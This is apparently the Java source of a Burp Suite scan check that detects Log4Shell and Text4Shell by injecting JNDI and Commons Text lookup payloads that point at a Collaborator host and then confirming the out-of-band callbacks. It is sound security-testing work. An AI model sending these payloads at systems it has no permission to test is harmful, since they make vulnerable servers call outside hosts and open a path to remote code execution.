package com.offensia.burp.checks;

import burp.api.montoya.collaborator.CollaboratorClient;
import burp.api.montoya.collaborator.CollaboratorPayload;
import burp.api.montoya.collaborator.Interaction;
import burp.api.montoya.collaborator.InteractionFilter;
import burp.api.montoya.core.ByteArray;
import burp.api.montoya.http.Http;
import burp.api.montoya.http.message.HttpRequestResponse;
import burp.api.montoya.scanner.AuditResult;
import burp.api.montoya.scanner.audit.insertionpoint.AuditInsertionPoint;
import burp.api.montoya.scanner.audit.issues.AuditIssue;
import burp.api.montoya.scanner.audit.issues.AuditIssueConfidence;
import burp.api.montoya.scanner.audit.issues.AuditIssueSeverity;
import burp.api.montoya.scanner.scancheck.ActiveScanCheck;

import java.util.ArrayList;
import java.util.List;

/**
 * Out-of-band RCE detection, ported from OffensIA's Log4Shell / Text4Shell
 * checks. A unique Burp Collaborator payload is interpolated into a JNDI lookup
 * (Log4Shell, CVE-2021-44228) and a Commons Text URL lookup (Text4Shell,
 * CVE-2022-42889); a Collaborator interaction confirms the vulnerable path
 * without running a command.
 */
public class OobRceCheck implements ActiveScanCheck {

    private final CollaboratorClient collaborator;

    public OobRceCheck(CollaboratorClient collaborator) {
        this.collaborator = collaborator;
    }

    @Override
    public String checkName() {
        return "OffensIA out-of-band RCE (Log4Shell / Text4Shell)";
    }

    @Override
    public AuditResult doCheck(HttpRequestResponse baseRequestResponse, AuditInsertionPoint insertionPoint, Http http) {
        List<Probe> probes = new ArrayList<>();
        probes.add(send(http, insertionPoint, "Log4Shell (CVE-2021-44228)", "JNDI lookup",
                host -> "${jndi:ldap://" + host + "/o}"));
        probes.add(send(http, insertionPoint, "Text4Shell (CVE-2022-42889)", "Commons Text URL lookup",
                host -> "${url:UTF-8:http://" + host + "/}"));

        // Collaborator interactions are asynchronous; poll briefly.
        for (int attempt = 0; attempt < 8; attempt++) {
            sleep(1000);
            for (Probe probe : probes) {
                if (probe.issue != null) continue;
                List<Interaction> interactions =
                        collaborator.getInteractions(InteractionFilter.interactionPayloadFilter(probe.host));
                if (!interactions.isEmpty()) {
                    probe.issue = AuditIssue.auditIssue(
                            probe.name + " confirmed out-of-band in " + insertionPoint.name(),
                            "A unique Collaborator " + probe.oracle + " (`" + probe.host + "`) was triggered through the `"
                                    + insertionPoint.name() + "` insertion point, confirming the vulnerable interpolation "
                                    + "path. No command was executed; the lookup reached the Collaborator server.",
                            "Patch the affected library and disable remote lookups.",
                            baseRequestResponse.request().url(),
                            AuditIssueSeverity.HIGH, AuditIssueConfidence.CERTAIN,
                            "Confirmed server-side out-of-band interaction from an injected lookup.", null,
                            AuditIssueSeverity.HIGH, probe.requestResponse);
                }
            }
            if (probes.stream().allMatch(p -> p.issue != null)) break;
        }

        List<AuditIssue> issues = new ArrayList<>();
        for (Probe probe : probes) {
            if (probe.issue != null) issues.add(probe.issue);
        }
        return AuditResult.auditResult(issues);
    }

    private Probe send(Http http, AuditInsertionPoint insertionPoint, String name, String oracle, PayloadTemplate template) {
        CollaboratorPayload payload = collaborator.generatePayload();
        String host = payload.toString();
        HttpRequestResponse requestResponse = http.sendRequest(
                insertionPoint.buildHttpRequestWithPayload(ByteArray.byteArray(template.render(host))));
        return new Probe(name, oracle, host, requestResponse);
    }

    private static void sleep(long millis) {
        try {
            Thread.sleep(millis);
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        }
    }

    private interface PayloadTemplate {
        String render(String host);
    }

    private static final class Probe {
        final String name;
        final String oracle;
        final String host;
        final HttpRequestResponse requestResponse;
        AuditIssue issue;

        Probe(String name, String oracle, String host, HttpRequestResponse requestResponse) {
            this.name = name;
            this.oracle = oracle;
            this.host = host;
            this.requestResponse = requestResponse;
        }
    }
}
